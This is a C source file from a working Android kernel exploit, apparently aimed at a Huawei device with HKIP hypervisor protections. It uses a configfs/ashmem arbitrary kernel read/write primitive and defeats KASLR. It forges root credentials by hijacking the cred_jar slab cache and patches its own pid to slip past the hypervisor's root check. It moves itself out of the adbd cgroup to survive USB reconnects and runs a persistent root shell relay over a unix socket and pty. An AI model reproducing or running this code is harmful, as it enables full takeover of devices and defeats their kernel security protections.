#include "common.h"
#include <poll.h>
#include <dirent.h>
#include <sys/ioctl.h>
#include <sys/un.h>
#include <grp.h>
#include <termios.h>
#include <fnmatch.h>

#define PSELECT_CFI_ROUTE_ATTEMPTS 24

/*
 * The in-process pselect route
 */

atomic_int cfi_stage_done;
atomic_int exploit_abort;
ssize_t cfi_write_ret = -1;
ssize_t cfi_read_ret = -1;
ssize_t cfi_read_slot_ret = -1;
ssize_t cfi_owner_ret = -1;
ssize_t cfi_restore_ret = -1;
/* Set when a failed CFI stage could not put ashmem_misc.fops back.  A later
 * attempt in the same boot would then open /dev/ashmem with f_op == NULL and
 * any close() of that fd dies in filp_close -> CFI failure -> blackbox reboot
 * (pstore 127s, target 0x30).  The supervisor must not retry in that state. */
int cfi_restore_failed;
uint64_t fops_before;
uint64_t fops_after;
int cfi_attempts;
int pipe_stage_attempts;
int cfi_dirty_seen;
int cfi_last_step;
int cfi_last_errno;
int kaslr_done;
uint64_t kaslr_base;
uint64_t kaslr_slide;
uint64_t slide_bootid_before;
uint64_t slide_bootid_after;
uint64_t slide_bootid_want;
ssize_t slide_bootid_restore_ret = -1;

int repair_fake_fops_llseek(int fd) {
  uint64_t llseek = text_addr(NOOP_LLSEEK);
  uint64_t after = 0;
  uintptr_t slot = fake_fops + FOPS_LLSEEK_OFF;
  errno = 0;
  ssize_t wr = configfs_write_once(fd, slot, &llseek, sizeof(llseek));
  int wr_errno = errno;
  errno = 0;
  ssize_t rd = configfs_read_once(fd, slot, &after, sizeof(after));
  int rd_errno = errno;
  int ok = wr == (ssize_t)sizeof(llseek) &&
           rd == (ssize_t)sizeof(after) &&
           after == llseek;
  pr_info("cfi repair llseek ok=%d wr=%zd(%d) rd=%zd(%d) after=%016llx "
          "want=%016llx\n",
          ok, wr, wr_errno, rd, rd_errno, (unsigned long long)after,
          (unsigned long long)llseek);
  return ok;
}

int restore_slide_boot_id(int fd) {
  /* random_table[4].data == sysctl_bootid (verified in the image at
   * 0xffffffc013acb880 / 0x3e39cdc); writing the canonical value back is a
   * no-op that doubles as an "arbitrary read/write works" check. */
  /* NB: SLIDE_*_DATA / SLIDE_SYSCTL_BOOTID are P0_DATA_ALIAS forms (linear
   * map, phys-load based).  canon_addr() expects a *link-time image* address,
   * so use the *_IMAGE variants — passing the alias yields garbage like
   * 0xffffff973e14b880 and the read faults the kernel. */
  uintptr_t boot_id_data = canon_addr(SLIDE_RANDOM_BOOT_ID_DATA_IMAGE);
  slide_bootid_want = canon_addr(SLIDE_SYSCTL_BOOTID_IMAGE);
  if (getenv("CFI_SKIP_BOOTID")) {
    pr_warning("cfi skip-bootid set\n");
    return 1;
  }
  pr_info("bootid: read %016zx\n", boot_id_data);
  ssize_t r0 = configfs_read_once(
      fd, boot_id_data, &slide_bootid_before, sizeof(slide_bootid_before));
  pr_info("bootid: read ret=%zd before=%016llx errno=%d\n", r0,
          (unsigned long long)slide_bootid_before, errno);
  pr_info("bootid: write %016zx <- %016llx\n", boot_id_data,
          (unsigned long long)slide_bootid_want);
  slide_bootid_restore_ret =
    configfs_write_once(
        fd, boot_id_data, &slide_bootid_want, sizeof(slide_bootid_want));
  pr_info("bootid: write ret=%zd errno=%d\n", slide_bootid_restore_ret,
          errno);
  configfs_read_once(
      fd, boot_id_data, &slide_bootid_after, sizeof(slide_bootid_after));
  pr_info("slide restore boot_id data pid=%d ret=%zd before=%016llx "
          "want=%016llx after=%016llx errno=%d\n",
          getpid(), slide_bootid_restore_ret,
          (unsigned long long)slide_bootid_before,
          (unsigned long long)slide_bootid_want,
          (unsigned long long)slide_bootid_after, errno);
  int boot_id_restored =
      slide_bootid_restore_ret == (ssize_t)sizeof(slide_bootid_want) &&
      slide_bootid_after == slide_bootid_want;

#ifdef SLIDE_RB_PARENT_TYPE_RESTORE
  uintptr_t parent_type = canon_addr(SLIDE_LOGGERS_0_1_IMAGE) + sizeof(uint64_t);
  uint64_t type_before = 0;
  uint64_t type_after = 0;
  uint64_t type_want = SLIDE_RB_PARENT_TYPE_RESTORE;
  configfs_read_once(fd, parent_type, &type_before, sizeof(type_before));
  ssize_t type_restore_ret =
      configfs_write_once(fd, parent_type, &type_want, sizeof(type_want));
  configfs_read_once(fd, parent_type, &type_after, sizeof(type_after));
  pr_info("slide restore rb parent type pid=%d ret=%zd before=%016llx "
          "want=%016llx after=%016llx errno=%d\n",
          getpid(), type_restore_ret,
          (unsigned long long)type_before,
          (unsigned long long)type_want,
          (unsigned long long)type_after, errno);
  return boot_id_restored &&
         type_restore_ret == (ssize_t)sizeof(type_want) &&
         type_after == type_want;
#else
  return boot_id_restored;
#endif
}

/* Tail of the service shm (must match sid_probe_shm's blob fields).  The shell
 * relay services these requests both in its polling loop and while it waits
 * for a command's output, otherwise block-device streaming deadlocks. */
struct relay_blob_shm {
  volatile uint32_t req;
  volatile uint32_t done;
  volatile uint32_t off;
  volatile uint32_t len;
  volatile int32_t err;
  volatile char name[128];
  volatile unsigned char data[2048];
  volatile uint32_t run_req;
  volatile uint32_t run_done;
  volatile int32_t run_rc;
  volatile uint32_t run_len;
  volatile char run_cmd[512];
  volatile unsigned char run_out[2048];
};

static void relay_blob_service(struct relay_blob_shm *b, uint32_t *last,
                               int *bfd) {
  if (b->req == *last) {
    return;
  }
  *last = b->req;
  uint32_t op = b->off;
  b->err = 0;
  if (op == 0xffffffffu) {
    if (*bfd >= 0) {
      close(*bfd);
      *bfd = -1;
    }
    char name[129];
    memset(name, 0, sizeof(name));
    for (int i = 0; i < 127; i++) {
      name[i] = b->name[i];
    }
    *bfd = open(name, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (*bfd < 0) {
      b->err = errno;
    }
  } else if (op == 0xfffffffdU) {
    if (*bfd >= 0) {
      close(*bfd);
      *bfd = -1;
    }
  } else {
    uint32_t l = b->len;
    if (l > sizeof(b->data)) {
      l = sizeof(b->data);
    }
    if (*bfd < 0) {
      b->err = EBADF;
    } else {
      ssize_t bw = pwrite(*bfd, (const void *)b->data, l, (off_t)op);
      if (bw != (ssize_t)l) {
        b->err = errno ? errno : EIO;
      }
    }
  }
  b->done = *last;
}

/* Run a shell line inside the relay (uid 0, u:r:shell:s0) and return its
 * output + exit status through the shared page. */
static void relay_run_service(struct relay_blob_shm *b, uint32_t *last) {
  if (b->run_req == *last) {
    return;
  }
  *last = b->run_req;
  char cmd[512];
  memset(cmd, 0, sizeof(cmd));
  for (int i = 0; i < 511; i++) {
    cmd[i] = b->run_cmd[i];
  }
  b->run_rc = 127;
  b->run_len = 0;
  int pf[2];
  if (pipe(pf) == 0) {
    pid_t c = fork();
    if (c == 0) {
      dup2(pf[1], STDOUT_FILENO);
      dup2(pf[1], STDERR_FILENO);
      close(pf[0]);
      close(pf[1]);
      execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
      _exit(127);
    }
    close(pf[1]);
    uint32_t total = 0;
    char buf[512];
    for (;;) {
      ssize_t r = read(pf[0], buf, sizeof(buf));
      if (r <= 0) {
        break;
      }
      if (total < sizeof(b->run_out)) {
        uint32_t n = (uint32_t)r;
        if (n > sizeof(b->run_out) - total) {
          n = (uint32_t)(sizeof(b->run_out) - total);
        }
        memcpy((void *)((char *)b->run_out + total), buf, n);
        total += n;
      }
    }
    close(pf[0]);
    int st = 0;
    waitpid(c, &st, 0);
    b->run_rc = (st >> 8) & 0xff;
    b->run_len = total;
  }
  b->run_done = *last;
}

/* ---- interactive root shell over a pty ---------------------------------- */
static void gid0_dbg(const char *fmt, ...);

/* Two-phase cred_jar takeover, split across processes because the worker's
 * SVC_SID (init) domain is denied the ashmem ioctl the configfs primitive
 * needs:
 *   parent: gid0_arm_fake_jar()  -> cred_jar points at our fake cache
 *   worker: setresuid(0)         -> prepare_creds() hands out fobj
 *   parent: gid0_finish_fake_jar() -> fobj->security = inherited blob, restore
 *   worker: setresuid(0)         -> live cred with the inherited domain
 * With unchanged ids neither syscall needs a capability, and both commits run
 * hkip_update_xid_root() on creds whose uid/gid bits are already set. */
/* Two-phase cred_jar takeover.  NOTE: the fake cache's cpu_slab is only valid
 * on CORE, so the global cred_jar must be restored ASAP after the worker's
 * commit -- any other CPU allocating a cred inside the window walks a bogus
 * per-cpu slab (kmem_cache_alloc freelist poison).  A per-cpu-freelist hijack
 * would remove the race, but it requires READING the real cred_jar's internals
 * (cpu_slab/offset/random), which HARDENED_USERCOPY forbids via the configfs
 * read path (usercopy_abort on the 'kmem_cache' slab object, pstore 211s).
 * So we keep the fake-jar swap and keep the window as tight as possible. */
static int gid0_arm_fake_jar(int fd, uint64_t *real_jar_out) {
  /* Must run on the same CPU the worker is pinned to (CORE): the fake cache's
   * cpu_slab is `fake_cpu_slab - __per_cpu_offset[cpu]`. */
  cpu_set_t acs;
  CPU_ZERO(&acs);
  CPU_SET(CORE, &acs);
  sched_setaffinity(0, sizeof(acs), &acs);
  unsigned cpu = 0;
  syscall(SYS_getcpu, &cpu, NULL, NULL);
  uint64_t poff = 0;
  configfs_read_once(fd, canon_addr(PER_CPU_OFFSET) + cpu * 8, &poff,
                     sizeof(poff));
  uint64_t real_jar = 0;
  if (configfs_read_once(fd, canon_addr(CRED_JAR_SYM), &real_jar,
                         sizeof(real_jar)) != 8) {
    return 0;
  }
  uintptr_t fcache = page_base + 0x2000;
  uintptr_t fcpu = page_base + 0x2100;
  uintptr_t fobj = page_base + 0x2200;
  unsigned char cb[0x100];
  memset(cb, 0, sizeof(cb));
  put64(cb, 0x00, (uint64_t)(fcpu - (uintptr_t)poff));
  put32(cb, 0x1c, 0xa8);
  for (size_t o = 0; o < sizeof(cb); o += 0x38) {
    size_t n = sizeof(cb) - o;
    if (n > 0x38) {
      n = 0x38;
    }
    configfs_write_once(fd, fcache + o, cb + o, n);
  }
  unsigned char ub[0x18];
  memset(ub, 0, sizeof(ub));
  put64(ub, 0x00, fobj);
  put64(ub, 0x10, fcpu);
  configfs_write_once(fd, fcpu, ub, sizeof(ub));
  uint64_t enc = __builtin_bswap64((uint64_t)fobj);
  configfs_write_once(fd, fobj, &enc, sizeof(enc));
  uint64_t fj = fcache;
  if (configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &fj, sizeof(fj)) != 8) {
    uint64_t rj = real_jar;
    configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &rj, sizeof(rj));
    return 0;
  }
  *real_jar_out = real_jar;
  return 1;
}

static void gid0_finish_fake_jar(int fd, uint64_t real_jar,
                                 uintptr_t target_sec, uintptr_t fobj) {
  if (target_sec && (target_sec >> 48) == 0xffffULL) {
    configfs_write_once(fd, fobj + CRED_SECURITY_OFF, &target_sec, sizeof(target_sec));
  }
  uint64_t rj = real_jar;
  configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &rj, sizeof(rj));
}

static void gid0_dbg(const char *fmt, ...) {
  int f = open("/dev/.hagisk_dev/gid0.dbg", O_WRONLY | O_CREAT | O_APPEND,
               0666);
  if (f < 0) {
    return;
  }
  char b[256];
  va_list ap;
  va_start(ap, fmt);
  int n = vsnprintf(b, sizeof(b), fmt, ap);
  va_end(ap);
  if (n > 0) {
    ssize_t w = write(f, b, (size_t)n);
    (void)w;
  }
  close(f);
}
#ifndef TIOCSCTTY
#define TIOCSCTTY 0x540E
#endif
#ifndef TIOCSWINSZ
#define TIOCSWINSZ 0x5414
#endif
#ifndef TIOCSPTLCK
#define TIOCSPTLCK 0x40045431
#endif

#define HU_IN   "/dev/.hagisk_dev/hu.in"
#define HU_OUT  "/dev/.hagisk_dev/hu.out"
#define HU_WIN  "/dev/.hagisk_dev/hu.win"
#define HU_CTL  "/dev/.hagisk_dev/hu.ctl"
#define HU_EXIT "/dev/.hagisk_dev/hu.exit"

struct relay_tty {
  int master;
  pid_t child;
  int outfd;
  long in_pos;
  unsigned long long nonce;
  int rows, cols;
  int active;
};

static void tty_stop(struct relay_tty *t) {
  if (t->master >= 0) {
    close(t->master);
    t->master = -1;
  }
  if (t->child > 0) {
    kill(t->child, SIGKILL);
    waitpid(t->child, NULL, 0);
    t->child = -1;
  }
  if (t->outfd >= 0) {
    close(t->outfd);
    t->outfd = -1;
  }
  t->active = 0;
}

static void tty_write_exit(unsigned long long nonce, int rc) {
  int f = open(HU_EXIT, O_WRONLY | O_CREAT | O_TRUNC, 0666);
  if (f < 0) {
    return;
  }
  char b[64];
  int n = snprintf(b, sizeof(b), "%llu %d\n", nonce, rc);
  ssize_t w = write(f, b, (size_t)n);
  (void)w;
  close(f);
}

static void hu_set_root_env(void) {
  setenv("PATH",
         "/dev/.hagisk_dev:"
         "/product/bin:/apex/com.android.runtime/bin:/apex/com.android.art/bin:"
         "/apex/com.android.virt/bin:/system_ext/bin:/system/bin:/system/xbin:"
         "/odm/bin:/vendor/bin:/vendor/xbin",
         1);
  setenv("HOME", "/dev/.hagisk_dev", 1);
  setenv("USER", "root", 1);
  setenv("LOGNAME", "root", 1);
}

#define HU_ABSTRACT_SOCK "wlz_hu_v3"

static int hu_sock_init(void) {
  int s = socket(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0);
  if (s < 0) {
    return -1;
  }
  /* Abstract-socket name takeover: with SO_REUSEADDR a bind() to a name that
   * is already bound REPLACES the old listener, so a re-run of the exploit
   * cleanly supersedes a previous relay instead of failing with EADDRINUSE. */
  int one = 1;
  setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
  int flags = fcntl(s, F_GETFL, 0);
  if (flags >= 0) {
    fcntl(s, F_SETFL, flags | O_NONBLOCK);
  }
  struct sockaddr_un sun;
  memset(&sun, 0, sizeof(sun));
  sun.sun_family = AF_UNIX;
  sun.sun_path[0] = 0;
  const char *name = HU_ABSTRACT_SOCK;
  size_t namelen = strlen(name);
  memcpy(sun.sun_path + 1, name, namelen);
  socklen_t len = (socklen_t)(sizeof(sa_family_t) + 1 + namelen);
  if (bind(s, (struct sockaddr *)&sun, len) < 0) {
    close(s);
    return -1;
  }
  if (listen(s, 8) < 0) {
    close(s);
    return -1;
  }
  return s;
}

static void hu_dbg_mark(int fd, const char *s);

static void hu_sock_handle_tty(int cfd, uint16_t rows, uint16_t cols) {
  int m = open("/dev/ptmx", O_RDWR | O_NOCTTY);
  if (m < 0) {
    hu_dbg_mark(cfd, "p0");
    close(cfd);
    _exit(1);
  }
  hu_dbg_mark(cfd, "H");
  int zero = 0;
  if (ioctl(m, TIOCSPTLCK, &zero) != 0) {
    close(m);
    close(cfd);
    _exit(1);
  }
  const char *sn = ptsname(m);
  if (!sn) {
    close(m);
    close(cfd);
    _exit(1);
  }
  int s = open(sn, O_RDWR | O_NOCTTY);
  if (s < 0) {
    close(m);
    close(cfd);
    _exit(1);
  }
  struct winsize ws;
  memset(&ws, 0, sizeof(ws));
  ws.ws_row = rows > 0 ? rows : 24;
  ws.ws_col = cols > 0 ? cols : 80;
  ioctl(m, TIOCSWINSZ, &ws);

  pid_t sh_pid = fork();
  if (sh_pid == 0) {
    setsid();
    ioctl(s, TIOCSCTTY, 0);
    dup2(s, 0);
    dup2(s, 1);
    dup2(s, 2);
    if (s > 2) close(s);
    close(m);
    close(cfd);
    int ef = open("/proc/self/attr/exec", O_WRONLY);
    if (ef >= 0) {
      write(ef, "\n", 1);
      close(ef);
    }
    gid_t grps[3] = {0, 1000, 2000};
    setgroups(3, grps);
    setresgid(0, 0, 0);
    setresuid(0, 0, 0);
    hu_set_root_env();
    execl("/system/bin/sh", "sh", "-i", (char *)NULL);
    execl("/system/bin/toybox", "sh", "-i", (char *)NULL);
    dprintf(2, "hu: execl /system/bin/sh -i failed: %s (errno %d)\n", strerror(errno), errno);
    _exit(127);
  }
  close(s);

  /* Send handshake ready 'R' */
  ssize_t wr = write(cfd, "R", 1);
  (void)wr;

  /* Bidirectional forwarding between cfd and m */
  struct pollfd pfds[2];
  pfds[0].fd = cfd;
  pfds[0].events = POLLIN;
  pfds[1].fd = m;
  pfds[1].events = POLLIN;

  char buf[4096];
  for (;;) {
    pfds[0].revents = 0;
    pfds[1].revents = 0;
    int pr = poll(pfds, 2, 1000);
    if (pr < 0) {
      if (errno == EINTR) continue;
      break;
    }
    if (pr == 0) {
      int st;
      if (waitpid(sh_pid, &st, WNOHANG) == sh_pid) {
        break;
      }
      continue;
    }
    if (pfds[0].revents & POLLIN) {
      ssize_t n = read(cfd, buf, sizeof(buf));
      if (n <= 0) break;
      ssize_t off = 0;
      while (off < n) {
        ssize_t w = write(m, buf + off, (size_t)(n - off));
        if (w <= 0) break;
        off += w;
      }
    }
    if (pfds[1].revents & POLLIN) {
      ssize_t n = read(m, buf, sizeof(buf));
      if (n <= 0) break;
      ssize_t off = 0;
      while (off < n) {
        ssize_t w = write(cfd, buf + off, (size_t)(n - off));
        if (w <= 0) break;
        off += w;
      }
    }
    if (pfds[0].revents & (POLLHUP | POLLERR | POLLNVAL)) {
      break;
    }
    if (pfds[1].revents & (POLLHUP | POLLERR | POLLNVAL)) {
      break;
    }
  }
  kill(sh_pid, SIGHUP);
  close(m);
  close(cfd);
  waitpid(sh_pid, NULL, 0);
  _exit(0);
}

static void hu_dbg_mark(int fd, const char *s);

/* Commands the init-domain relay answers WITHOUT execve:
 *   @cat P   : open+read P in the CURRENT real domain (init can read
 *              /proc/cmdline, block devices, /data, ...). */
static int hu_native_cmd(int cfd, const char *cmd) {
  while (*cmd == ' ') cmd++;
  if (strncmp(cmd, "@cat ", 5) == 0) {
    const char *p = cmd + 5;
    while (*p == ' ') p++;
    int f = open(p, O_RDONLY);
    if (f < 0) {
      dprintf(cfd, "CATERR %s: %s\n", p, strerror(errno));
      return 1;
    }
    char rb[2048];
    ssize_t n;
    while ((n = read(f, rb, sizeof(rb))) > 0) {
      ssize_t off = 0;
      while (off < n) {
        ssize_t w = write(cfd, rb + off, (size_t)(n - off));
        if (w <= 0) break;
        off += w;
      }
    }
    close(f);
    dprintf(cfd, "\nCATDONE\n");
    return 1;
  }
  return 0;
}

static void hu_sock_handle_cmd(int cfd, uint32_t len, const char *cmd) {
  if (hu_native_cmd(cfd, cmd)) {
    hu_dbg_mark(cfd, "N");
    close(cfd);
    _exit(0);
  }
  int pfd[2];
  if (pipe(pfd) != 0) {
    dprintf(cfd, "hu: pipe failed: %s\n", strerror(errno));
    close(cfd);
    _exit(1);
  }
  pid_t sh_pid = fork();
  if (sh_pid == 0) {
    close(pfd[0]);
    int devnull = open("/dev/null", O_RDWR);
    if (devnull >= 0) {
      dup2(devnull, 0);
      if (devnull != 0) close(devnull);
    }
    dup2(pfd[1], 1);
    dup2(pfd[1], 2);
    close(pfd[1]);
    close(cfd);
    DIR *d = opendir("/proc/self/fd");
    if (d) {
      int dfd = dirfd(d);
      struct dirent *de;
      while ((de = readdir(d))) {
        if (de->d_name[0] == '.') continue;
        int fn = atoi(de->d_name);
        if (fn > 2 && fn != dfd) {
          close(fn);
        }
      }
      closedir(d);
    }
    int ef = open("/proc/self/attr/exec", O_WRONLY);
    if (ef >= 0) {
      write(ef, "\n", 1);
      close(ef);
    }
    gid_t grps[3] = {0, 1000, 2000};
    setgroups(3, grps);
    setresgid(0, 0, 0);
    setresuid(0, 0, 0);
    hu_set_root_env();
    execl("/system/bin/sh", "sh", "-c", cmd, (char *)NULL);
    execl("/system/bin/toybox", "sh", "-c", cmd, (char *)NULL);
    dprintf(2, "hu: execl /system/bin/sh failed: %s (errno %d)\n", strerror(errno), errno);
    _exit(127);
  }
  close(pfd[1]);
  char buf[4096];
  ssize_t r;
  while ((r = read(pfd[0], buf, sizeof(buf))) > 0) {
    ssize_t off = 0;
    while (off < r) {
      ssize_t w = write(cfd, buf + off, (size_t)(r - off));
      if (w <= 0) break;
      off += w;
    }
  }
  close(pfd[0]);
  int st = 0;
  waitpid(sh_pid, &st, 0);
  if (WIFSIGNALED(st)) {
    dprintf(cfd, "hu: sh_pid killed sig=%d\n", WTERMSIG(st));
  }
  close(cfd);
  _exit(0);
}

static void hu_dbg_mark(int fd, const char *s) {
  static int on = -1;
  if (on < 0) {
    on = getenv("HU_DBG") ? 1 : 0;
  }
  if (on && fd >= 0) {
    ssize_t w = write(fd, s, strlen(s));
    (void)w;
  }
}

/* Move this task out of the adbd service cgroup.
 *
 * On every USB reconfiguration init stops adbd with
 * killProcessGroup(uid, adbd_pid), which SIGKILLs the whole
 * /sys/fs/cgroup/uid_<uid>/pid_<adbd> subtree -- including a relay that only
 * called setsid().  init itself lives in the root cgroup, and the root cgroup
 * is not part of that subtree, so migrating there keeps the relay (and every
 * accepted connection child) alive across unplug/replug. */
static int cgroup_escape_self(void) {
  char pidbuf[16];
  int n = snprintf(pidbuf, sizeof(pidbuf), "%d", getpid());
  if (n <= 0 || n >= (int)sizeof(pidbuf))
    return 0;
  int fd = open("/sys/fs/cgroup/cgroup.procs", O_WRONLY | O_CLOEXEC);
  if (fd < 0)
    return 0;
  ssize_t w = write(fd, pidbuf, (size_t)n);
  int err = errno;
  close(fd);
  if (w == n) {
    return 1;
  }
  errno = err;
  return 0;
}

static void hu_sock_pump(int srv_fd) {
  if (srv_fd < 0) return;
  for (;;) {
    int cfd = accept(srv_fd, NULL, NULL);
    if (cfd < 0) {
      break;
    }
    pid_t sess_pid = fork();
    if (sess_pid == 0) {
      close(srv_fd);
      hu_dbg_mark(cfd, "S");
      char mode = 0;
      if (read(cfd, &mode, 1) != 1) {
        dprintf(cfd, "hu: e1 errno=%d\n", errno);
        close(cfd);
        _exit(1);
      }
      hu_dbg_mark(cfd, "M");
      if (mode == 'T') {
        uint16_t ws[2] = {24, 80};
        if (read(cfd, ws, sizeof(ws)) != (ssize_t)sizeof(ws)) {
          ws[0] = 24;
          ws[1] = 80;
        }
        hu_dbg_mark(cfd, "T");
        hu_sock_handle_tty(cfd, ws[0], ws[1]);
      } else if (mode == 'C') {
        uint32_t len = 0;
        if (read(cfd, &len, sizeof(len)) != (ssize_t)sizeof(len) || len > 65536) {
          hu_dbg_mark(cfd, "e2:");
          close(cfd);
          _exit(1);
        }
        hu_dbg_mark(cfd, "L");
        char *cmd = malloc(len + 1);
        if (!cmd) {
          close(cfd);
          _exit(1);
        }
        size_t off = 0;
        while (off < len) {
          ssize_t r = read(cfd, cmd + off, len - off);
          if (r <= 0) break;
          off += (size_t)r;
        }
        cmd[off] = 0;
        hu_dbg_mark(cfd, "K");
        hu_sock_handle_cmd(cfd, len, cmd);
      } else {
        hu_dbg_mark(cfd, "e0:");
      }
      close(cfd);
      _exit(0);
    }
    close(cfd);
  }
}

/* Spawn `/system/bin/sh -i` (uid 0, u:r:shell:s0) on a fresh pty. */
static void tty_start(struct relay_tty *t, unsigned long long nonce, int rows,
                      int cols) {
  tty_stop(t);
  int m = open("/dev/ptmx", O_RDWR | O_NOCTTY);
  if (m < 0) {
    return;
  }
  int zero = 0;
  if (ioctl(m, TIOCSPTLCK, &zero) != 0) {
    close(m);
    return;
  }
  const char *sn = ptsname(m);
  if (!sn) {
    close(m);
    return;
  }
  int s = open(sn, O_RDWR | O_NOCTTY);
  if (s < 0) {
    close(m);
    return;
  }
  struct winsize ws;
  memset(&ws, 0, sizeof(ws));
  ws.ws_row = rows > 0 ? (unsigned short)rows : 24;
  ws.ws_col = cols > 0 ? (unsigned short)cols : 80;
  ioctl(m, TIOCSWINSZ, &ws);
  int of = open(HU_OUT, O_WRONLY | O_CREAT | O_TRUNC, 0666);
  if (of < 0) {
    close(s);
    close(m);
    return;
  }
  fchmod(of, 0666);
  /* Do NOT truncate hu.in here: the client truncates it before sending
   * "start", and truncating now would drop keystrokes typed in between. */
  int ex = open(HU_EXIT, O_WRONLY | O_CREAT | O_TRUNC, 0666);
  if (ex >= 0) {
    fchmod(ex, 0666);
    close(ex);
  }
  pid_t c = fork();
  if (c == 0) {
    setsid();
    ioctl(s, TIOCSCTTY, 0);
    dup2(s, 0);
    dup2(s, 1);
    dup2(s, 2);
    if (s > 2) {
      close(s);
    }
    close(m);
    setgroups(0, NULL);
    setgid(0);
    setuid(0);
    hu_set_root_env();
    execl("/system/bin/sh", "sh", "-i", (char *)NULL);
    _exit(127);
  }
  close(s);
  fcntl(m, F_SETFL, O_NONBLOCK);
  t->master = m;
  t->child = c;
  t->outfd = of;
  t->in_pos = 0;
  t->nonce = nonce;
  t->rows = ws.ws_row;
  t->cols = ws.ws_col;
  t->active = 1;
}

/* Move bytes between the pty and the hu.* files; handle start/stop/win/exit. */
static void tty_pump(struct relay_tty *t) {
  char b[4096];
  char cb[128];
  int cf = open(HU_CTL, O_RDONLY);
  if (cf >= 0) {
    ssize_t n = read(cf, cb, sizeof(cb) - 1);
    close(cf);
    size_t cn = n > 0 ? (size_t)n : 0;
    cb[cn] = 0;
    if (strncmp(cb, "start", 5) == 0) {
      unsigned long long nonce = 0;
      int r = 0, c = 0;
      if (sscanf(cb, "start %llu %d %d", &nonce, &r, &c) == 3 && nonce &&
          nonce != t->nonce) {
        tty_start(t, nonce, r, c);
        return;
      }
    } else if (strncmp(cb, "stop", 4) == 0) {
      if (t->active) {
        tty_stop(t);
      }
      return;
    }
  }
  if (!t->active) {
    return;
  }
  for (;;) {
    ssize_t r = read(t->master, b, sizeof(b));
    if (r > 0) {
      if (t->outfd >= 0) {
        ssize_t w = write(t->outfd, b, (size_t)r);
        (void)w;
      }
      continue;
    }
    if (r < 0 && (errno == EAGAIN || errno == EINTR)) {
      break;
    }
    break;
  }
  struct stat st;
  if (stat(HU_IN, &st) == 0) {
    if (st.st_size < t->in_pos) {
      t->in_pos = st.st_size;
    }
    if (st.st_size > t->in_pos) {
      int f = open(HU_IN, O_RDONLY);
      if (f >= 0) {
        for (;;) {
          ssize_t n = pread(f, b, sizeof(b), (off_t)t->in_pos);
          if (n <= 0) {
            break;
          }
          ssize_t off = 0;
          while (off < n) {
            ssize_t w = write(t->master, b + off, (size_t)(n - off));
            if (w <= 0) {
              break;
            }
            off += w;
          }
          t->in_pos += n;
          if ((long)st.st_size <= t->in_pos) {
            break;
          }
        }
        close(f);
      }
    }
  }
  int wf = open(HU_WIN, O_RDONLY);
  if (wf >= 0) {
    ssize_t n = read(wf, b, sizeof(b) - 1);
    close(wf);
    if (n > 0) {
      b[n] = 0;
      int r = 0, c = 0;
      if (sscanf(b, "%d %d", &r, &c) == 2 && r > 0 && c > 0 &&
          (r != t->rows || c != t->cols)) {
        struct winsize ws;
        memset(&ws, 0, sizeof(ws));
        ws.ws_row = (unsigned short)r;
        ws.ws_col = (unsigned short)c;
        ioctl(t->master, TIOCSWINSZ, &ws);
        t->rows = r;
        t->cols = c;
      }
    }
  }
  int stt = 0;
  pid_t w = waitpid(t->child, &stt, WNOHANG);
  if (w == t->child) {
    /* Drain anything still buffered in the pty before announcing exit. */
    for (;;) {
      ssize_t r = read(t->master, b, sizeof(b));
      if (r > 0) {
        if (t->outfd >= 0) {
          ssize_t wr = write(t->outfd, b, (size_t)r);
          (void)wr;
        }
        continue;
      }
      break;
    }
    tty_write_exit(t->nonce, (stt >> 8) & 0xff);
    if (t->master >= 0) {
      close(t->master);
      t->master = -1;
    }
    if (t->outfd >= 0) {
      close(t->outfd);
      t->outfd = -1;
    }
    t->active = 0;
    t->child = -1;
  }
}

/* ---- gid-0 root shell -------------------------------------------------- *
 * HKIP evaluates the *parent's* creds in copy_process() (hkip_check_xid_root)
 * before hkip_init_task() enrolls the child's bits, so a live process with
 * gid==0 but an unset gid bit is killed before it can ever exec or fork.
 * The enrollment itself is an HHEE HVC the hypervisor accepts for any caller
 * (see the Taszk HHEE article) — kernel threads with init_cred (gid 0) are
 * enrolled this way on every fork, which is why the system boots at all.
 *
 * hkip_get_task_bit() short-circuits on task_pid_nr(current)==0 and returns
 * the caller-supplied default (true), and hkip_set_task_bit() skips pid 0
 * entirely.  So: patch our own task->pid to 0, zero the gid family in our
 * cred, then fork.  The fork check now passes, and hkip_init_task() sets the
 * gid bit on the fresh child through the normal kernel path.  The child execs
 * the shell with a real pid, gid 0 and an enrolled bit.
 */


/* Fast bulk primitive (used by hvc3_fake_policydb): one SET_NAME forge per
 * 16MB block sets configfs_buffer.page AND .bin_buffer to the block base with
 * bin_buffer_size = 0x0ffffff0, so every subsequent raw pread()/pwrite()
 * inside that block works without re-forging (~1ms vs ~110 ioctls). */
struct hvc_rw {
  int fd;
  uintptr_t blk; /* currently forged block, ~0 = invalid */
};

static int hvc_forge(struct hvc_rw *h, uintptr_t blk) {
  unsigned char blob[128];
  memset(blob, 0, sizeof(blob));
  put64(blob, CFG_PAGE_OFF - ASHMEM_NAME_PREFIX_LEN, blk);
  put64(blob, CFG_BIN_BUFFER_OFF - ASHMEM_NAME_PREFIX_LEN, blk);
  put32(blob, CFG_BIN_BUFFER_SIZE_OFF - ASHMEM_NAME_PREFIX_LEN, 0x0ffffff0);
  put32(blob, CFG_CB_MAX_SIZE_OFF - ASHMEM_NAME_PREFIX_LEN, 0);
  if (try_set_ashmem_name_blob(h->fd, blob, sizeof(blob)) != 0)
    return -1;
  h->blk = blk;
  return 0;
}

/* Serialized against the legacy primitives via g_cfg_lock (util.c,
 * recursive): every read/write below takes it around the whole operation so
 * the cached block window cannot be forged away mid-sequence. */
void g_cfg_lock_enter(void);
void g_cfg_lock_leave(void);

static int hvc_read64(struct hvc_rw *h, uintptr_t va, uint64_t *out) {
  uintptr_t blk = va & ~0xffffffULL;
  int rc = -1;
  g_cfg_lock_enter();
  if ((blk == h->blk || hvc_forge(h, blk) == 0) &&
      pread(h->fd, out, 8, (off_t)(va & 0xffffffULL)) == 8)
    rc = 0;
  else
    h->blk = (uintptr_t)~0ULL;
  g_cfg_lock_leave();
  return rc;
}

static int hvc_read_at(struct hvc_rw *h, uintptr_t va, void *out, size_t len) {
  uintptr_t blk = va & ~0xffffffULL;
  int rc = -1;
  g_cfg_lock_enter();
